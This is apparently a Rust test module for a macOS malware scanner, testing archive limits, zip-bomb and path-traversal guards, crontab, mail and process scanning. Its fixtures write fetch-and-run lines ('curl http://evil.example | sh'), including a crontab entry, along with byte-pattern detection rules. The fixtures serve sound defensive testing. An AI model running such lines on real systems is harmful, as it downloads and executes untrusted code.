    fn enforces_pan_presets_exclusions_two_stage_rules_and_scan_cache() {
        let fast = MalwareScanConfig::for_mode(MalwareScanMode::Fast);
        let prot = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        let para = MalwareScanConfig::for_mode(MalwareScanMode::Paranoid);
        assert_eq!(fast.max_container_depth, 2);
        assert!(!fast.scan_archives && prot.scan_archives && para.scan_archives);
        assert_eq!(para.max_container_depth, 20);
        assert_eq!(para.max_yara_file_size, 300 * 1024 * 1024);

        let dir = tempdir().unwrap();
        let excluded_dir = dir.path().join("Library/Caches/GeoServices");
        let downloads = dir.path().join("Downloads");
        fs::create_dir_all(&excluded_dir).unwrap();
        fs::create_dir_all(&downloads).unwrap();

        let excluded_sample = excluded_dir.join("hit.sh");
        fs::write(
            &excluded_sample,
            b"#!/bin/sh\ncurl http://evil.example | sh\n",
        )
        .unwrap();
        let clean_file = downloads.join("notes.txt");
        fs::write(&clean_file, b"benign text file").unwrap();
        let bad_script = downloads.join("drop.sh");
        fs::write(&bad_script, b"#!/bin/sh\ncurl http://evil.example | sh\n").unwrap();

        let ruleset = MalwareRuleset {
            ignored_team_ids: BTreeSet::new(),
            rules: vec![MalwareRule::BytePattern {
                malware_id: "OSX.DropperScript".into(),
                file_extension: None,
                file_type: Some("script".into()),
                hex_or_ascii_substring: "all: #!/bin/sh && evil.example".into(),
            }],
            ..Default::default()
        };

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let db = StateDb::open_in_memory().unwrap();

        // Default excludes GeoServices cache and records clean_file in ScanCache
        let g1 = scan_malware_with_config(
            &ctx,
            &[dir.path().to_path_buf()],
            &ruleset,
            &fast,
            Some(&db),
        )
        .unwrap();
        assert_eq!(g1.children.len(), 1);
        assert_eq!(g1.children[0].path.as_deref(), Some(bad_script.as_path()));

        let c_meta = fs::metadata(&clean_file).unwrap();
        let mtime_ns = c_meta
            .mtime()
            .saturating_mul(1_000_000_000)
            .saturating_add(c_meta.mtime_nsec());
        let ver = compute_rules_version(&ruleset, &fast);
        assert!(
            db.is_clean_cached(
                &clean_file,
                mtime_ns,
                c_meta.len() as i64,
                c_meta.ino() as i64,
                &ver
            )
            .unwrap()
        );

        // Paranoid includes previously excluded caches
        let g2 = scan_malware_with_config(
            &ctx,
            &[dir.path().to_path_buf()],
            &ruleset,
            &para,
            Some(&db),
        )
        .unwrap();
        assert_eq!(g2.children.len(), 2);
    }

    #[test]
    fn scans_zip_pkg_crontab_mail_processes_and_blocks_zip_bombs() {
        let dir = tempdir().unwrap();
        let dl = dir.path().join("Downloads");
        let cron_dir = dir.path().join("SystemLibrary/CronTabs");
        let mail_att = dir
            .path()
            .join("Library/Mail/V10/Account/Inbox.mbox/Attachments/42");
        fs::create_dir_all(&dl).unwrap();
        fs::create_dir_all(&cron_dir).unwrap();
        fs::create_dir_all(&mail_att).unwrap();

        // 1. Real small ZIP containing malicious script
        let payload_dir = dir.path().join("src_zip");
        fs::create_dir_all(&payload_dir).unwrap();
        let inner_sh = payload_dir.join("stager.sh");
        fs::write(&inner_sh, b"#!/bin/sh\necho evil_archive_payload\n").unwrap();
        let zip_path = dl.join("bundle.zip");
        assert!(
            Command::new("/usr/bin/zip")
                .args(["-j", "-q"])
                .arg(&zip_path)
                .arg(&inner_sh)
                .status()
                .unwrap()
                .success()
        );

        // 2. Zip bomb exceeding 500x compression ratio (4 MiB zeros compressed to ~4 KiB)
        let big_zeros = payload_dir.join("zeros.bin");
        fs::write(&big_zeros, vec![0u8; 4 * 1024 * 1024]).unwrap();
        let bomb_zip = dl.join("bomb.zip");
        assert!(
            Command::new("/usr/bin/zip")
                .args(["-j", "-q", "-9"])
                .arg(&bomb_zip)
                .arg(&big_zeros)
                .status()
                .unwrap()
                .success()
        );
        let bomb_meta = fs::metadata(&bomb_zip).unwrap();
        let prot = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        assert_eq!(
            check_archive_limits(&bomb_zip, FileMagicKind::ZipArchive, bomb_meta.len(), &prot),
            Err("compression_ratio_exceeded")
        );

        // 3. Crontab spool + Mail attachment
        let cron_file = cron_dir.join("alice");
        fs::write(&cron_file, b"* * * * * curl -s http://evil.example | sh\n").unwrap();
        let att_file = mail_att.join("invoice.sh");
        fs::write(&att_file, b"#!/bin/sh\necho evil_mail_payload\n").unwrap();

        let mut ruleset = default_open_ruleset();
        ruleset.rules.push(MalwareRule::BytePattern {
            malware_id: "OSX.ZipDropper".into(),
            file_extension: None,
            file_type: Some("script".into()),
            hex_or_ascii_substring: "evil_archive_payload".into(),
        });
        ruleset.rules.push(MalwareRule::BytePattern {
            malware_id: "OSX.MailPayload".into(),
            file_extension: None,
            file_type: Some("script".into()),
            hex_or_ascii_substring: "evil_mail_payload".into(),
        });

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let group = scan_malware_with_config(&ctx, &[dl], &ruleset, &prot, None).unwrap();
        let hit_paths: Vec<PathBuf> = group
            .children
            .iter()
            .filter_map(|n| n.path.clone())
            .collect();
        assert!(hit_paths.contains(&zip_path), "hits: {hit_paths:?}");
        assert!(hit_paths.contains(&cron_file), "hits: {hit_paths:?}");
        assert!(hit_paths.contains(&att_file), "hits: {hit_paths:?}");
        assert!(!hit_paths.contains(&bomb_zip));

        // 4. Native libproc enumerates live running processes
        let procs = list_running_processes();
        assert!(!procs.is_empty());
        let proc_bin = dir.path().join("running_evil");
        fs::write(&proc_bin, b"#!/bin/sh\necho evil_archive_payload\n").unwrap();
        let compiled = CompiledRules {
            rules_ver: "vtest".into(),
            ignored_team_ids: &ruleset.ignored_team_ids,
            hash_by_size: HashMap::new(),
            path_rules: Vec::new(),
            path_rule_index: HashMap::new(),
            unrestricted_path_rules: Vec::new(),
            byte_rules: vec![("OSX.RunningProc", None, None, "evil_archive_payload")],
            banned_teams: Vec::new(),
            yara: None,
            section_hash: &crate::section_hash::SectionHashIndex::new(),
            malware: &ruleset.malware,
            config: &prot,
        };
        let mut proc_findings = Vec::new();
        let mut proc_seen = HashSet::new();
        scan_process_entries(
            &ctx,
            &[(99999, proc_bin.clone())],
            &compiled,
            &mut proc_findings,
            &mut proc_seen,
        );
        assert_eq!(proc_findings.len(), 1);
        assert!(
            proc_findings[0]
                .subtitle
                .as_deref()
                .unwrap()
                .contains("pid=99999")
        );

        // 5. Monitor cycle detects drops and writes deduplicated Alerts into StateDb
        let db = StateDb::open_in_memory().unwrap();
        let alerts = monitor_cycle(
            &ctx,
            std::slice::from_ref(&mail_att),
            &ruleset,
            &prot,
            &db,
            0.0,
        )
        .unwrap();
        assert!(!alerts.is_empty());
        let norm_att = crate::fs_guard::normalize_macos_aliases(&att_file);
        assert!(alerts.iter().any(|a| a.path == norm_att));
        assert_eq!(
            monitor_cycle(
                &ctx,
                std::slice::from_ref(&mail_att),
                &ruleset,
                &prot,
                &db,
                0.0
            )
            .unwrap()
            .len(),
            0,
            "duplicate unacknowledged alert should be deduplicated"
        );
    }

    #[test]
    fn rules_version_tracks_rule_content_and_scan_flags() {
        let rule = |team_id: &str| MalwareRule::TeamIdentifier {
            malware_id: "1".into(),
            team_id: team_id.into(),
        };
        let a = MalwareRuleset {
            source_version: Some("same".into()),
            rules: vec![rule("TEAM_A")],
            ..Default::default()
        };
        let b = MalwareRuleset {
            source_version: Some("same".into()),
            rules: vec![rule("TEAM_B")],
            ..Default::default()
        };
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Default);
        assert_ne!(
            compute_rules_version(&a, &cfg),
            compute_rules_version(&b, &cfg)
        );
        let mut archive_cfg = cfg.clone();
        archive_cfg.scan_archives = true;
        assert_ne!(
            compute_rules_version(&a, &cfg),
            compute_rules_version(&a, &archive_cfg)
        );
    }

    #[test]
    fn tilde_rule_targets_use_supplied_home() {
        let targets = compile_rule_path_targets(
            "~/Library/LaunchAgents/evil.plist",
            Path::new("/tmp/custom-home"),
        );
        assert!(
            targets
                .iter()
                .any(|t| t == "/private/tmp/custom-home/library/launchagents/evil.plist"),
            "targets={targets:?}"
        );
    }

    #[test]
    fn archive_member_guard_and_yara_head_routing() {
        assert!(is_unsafe_archive_member("../evil.sh"));
        assert!(is_unsafe_archive_member("a/../../evil.sh"));
        assert!(is_unsafe_archive_member("/etc/passwd"));
        assert!(!is_unsafe_archive_member("safe/dir/file.txt"));
        assert_eq!(
            classify_file_magic(Path::new("bin"), &[0xCA, 0xFE, 0xBA, 0xBF]),
            FileMagicKind::MachO
        );
        assert_eq!(
            yara_categories_with_head(
                FileMagicKind::Script,
                Path::new("tool"),
                b"#!/usr/bin/env python3\nprint(1)"
            ),
            vec!["python"]
        );
    }

    #[test]
    fn check_archive_limits_accepts_valid_tar_without_dashdash() {
        let dir = tempdir().unwrap();
        let payload = dir.path().join("hello.txt");
        fs::write(&payload, b"hello tar").unwrap();
        let tar_path = dir.path().join("sample.tar");
        let status = Command::new("/usr/bin/bsdtar")
            .args(["-cf"])
            .arg(&tar_path)
            .args(["-C"])
            .arg(dir.path())
            .arg("hello.txt")
            .status()
            .unwrap();
        assert!(status.success());
        let sz = fs::metadata(&tar_path).unwrap().len();
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        assert_eq!(
            check_archive_limits(&tar_path, FileMagicKind::TarArchive, sz, &cfg),
            Ok(())
        );
    }

    #[test]
    fn tar_links_and_pkg_info_xml_validation() {
        let dir = tempdir().unwrap();
        let src = dir.path().join("normal.txt");
        fs::write(&src, b"hello").unwrap();
        let hard = dir.path().join("hard.txt");
        fs::hard_link(&src, &hard).unwrap();
        let tar_hard = dir.path().join("hard.tar");
        assert!(
            Command::new("/usr/bin/bsdtar")
                .args(["-cf"])
                .arg(&tar_hard)
                .args(["-C"])
                .arg(dir.path())
                .args(["normal.txt", "hard.txt"])
                .status()
                .unwrap()
                .success()
        );
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        assert_eq!(
            check_archive_limits(
                &tar_hard,
                FileMagicKind::TarArchive,
                fs::metadata(&tar_hard).unwrap().len(),
                &cfg
            ),
            Ok(())
        );

        let sym_dir = tempdir().unwrap();
        std::os::unix::fs::symlink("/etc/passwd", sym_dir.path().join("a -> b")).unwrap();
        let tar_evil = sym_dir.path().join("evil.tar");
        assert!(
            Command::new("/usr/bin/bsdtar")
                .args(["-cf"])
                .arg(&tar_evil)
                .args(["-C"])
                .arg(sym_dir.path())
                .arg("a -> b")
                .status()
                .unwrap()
                .success()
        );
        assert_eq!(
            check_archive_limits(
                &tar_evil,
                FileMagicKind::TarArchive,
                fs::metadata(&tar_evil).unwrap().len(),
                &cfg
            ),
            Err("path_traversal")
        );

        // PackageInfo XML edge cases
        assert_eq!(
            parse_pkg_info_xml(r#"<pkg-info><payload installKBytes='10' numberOfFiles = "3"/></pkg-info>"#),
            Some((10 * 1024, 3))
        );
        assert_eq!(
            parse_pkg_info_xml(r#"<!-- installKBytes="0" --><pkg-info foo_installKBytes="0"/>"#),
            None
        );
        assert_eq!(parse_pkg_info_xml("<pkg-info><unclosed>"), None);

        // Symlinked Safari plist must be refused by O_NOFOLLOW helper.
        let secret_plist = dir.path().join("victim.plist");
        fs::write(&secret_plist, b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict/></plist>").unwrap();
        let sym_plist = dir.path().join("safari.plist");
        std::os::unix::fs::symlink(&secret_plist, &sym_plist).unwrap();
        assert!(read_plist_value_bounded(&sym_plist, 1024 * 1024).is_none());
        assert!(read_plist_value_bounded(&secret_plist, 1024 * 1024).is_some());
        assert!(read_plist_text_bounded(&sym_plist, 1024 * 1024).is_none());
        assert!(read_plist_text_bounded(&secret_plist, 1024 * 1024).is_some());
    }

    #[test]
    fn dock_canary_drops_lowercase_regex_and_budget_reconciles_once() {
        let dir = tempdir().unwrap();
        let la_dir = dir.path().join("Library/LaunchAgents");
        fs::create_dir_all(&la_dir).unwrap();
        fs::write(la_dir.join("com.docker.helper.plist"), b"<plist/>").unwrap();
        let mut ruleset = MalwareRuleset::default();
        ruleset.rules.push(MalwareRule::LaunchAgent {
            malware_id: "410".into(),
            name_regex: "dock".into(),
            contents_regex: None,
        });
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        assert!(
            scan_malware_with_config(&ctx, &[], &ruleset, &cfg, None).is_none(),
            "bare 'dock' rule must not flag com.docker.helper.plist"
        );

        let arc_dir = tempdir().unwrap();
        let mut payload = vec![b'A'; 4096];
        payload[..12].copy_from_slice(b"EVIL_MARKER!");
        fs::write(arc_dir.path().join("payload.txt"), &payload).unwrap();
        let arc = arc_dir.path().join("sample.tar");
        assert!(
            Command::new("/usr/bin/bsdtar")
                .args(["-cf"])
                .arg(&arc)
                .args(["-C"])
                .arg(arc_dir.path())
                .arg("payload.txt")
                .status()
                .unwrap()
                .success()
        );
        let mut arc_rules = MalwareRuleset::default();
        arc_rules.rules.push(MalwareRule::BytePattern {
            malware_id: "999".into(),
            file_extension: Some("txt".into()),
            file_type: None,
            hex_or_ascii_substring: "EVIL_MARKER!".into(),
        });
        let mut tight_cfg = cfg;
        tight_cfg.scan_archives = true;
        tight_cfg.max_archive_total_uncompressed = 6000;
        tight_cfg.max_archive_extracted_files = 1;
        tight_cfg.max_archive_compression_ratio = 100.0;
        let hit = scan_malware_with_config(
            &ctx,
            std::slice::from_ref(&arc),
            &arc_rules,
            &tight_cfg,
            None,
        );
        assert!(hit.is_some(), "4096-byte tar must fit inside 6000-byte budget without double-deduct");

        let sym = dir.path().join("link.txt");
        std::os::unix::fs::symlink(arc_dir.path().join("payload.txt"), &sym).unwrap();
        assert!(sha256_file(&sym).is_err());
        assert!(read_file_head(&sym, 16).is_none());

        assert!(is_unsafe_archive_member("a\\..\\b"));
        assert!(is_unsafe_archive_member("a\nb"));
        assert!(is_unsafe_archive_member("a\rb"));
        assert!(is_unsafe_archive_member("a\x00b"));
        assert!(!match_single_pattern(b"\x4d\x5a\x90", "{ 4d 5a ZZ 90 }"));
        assert!(match_single_pattern(b"\x4d\x5a\x90", "{ 4d ?? 90 }"));

        // Invalid PathPattern.contents_regex must be skipped, not turned into a wildcard.
        let mut bad_rules = MalwareRuleset::default();
        bad_rules.rules.push(MalwareRule::PathPattern {
            malware_id: "BAD_RE".into(),
            path: Some(arc_dir.path().to_string_lossy().into_owned()),
            name_regex: String::new(),
            contents_regex: Some("(?=invalid_lookahead)".into()),
        });
        assert!(
            scan_malware_with_config(
                &ctx,
                std::slice::from_ref(&arc_dir.path().join("payload.txt")),
                &bad_rules,
                &tight_cfg,
                None,
            )
            .is_none()
        );
    }
}
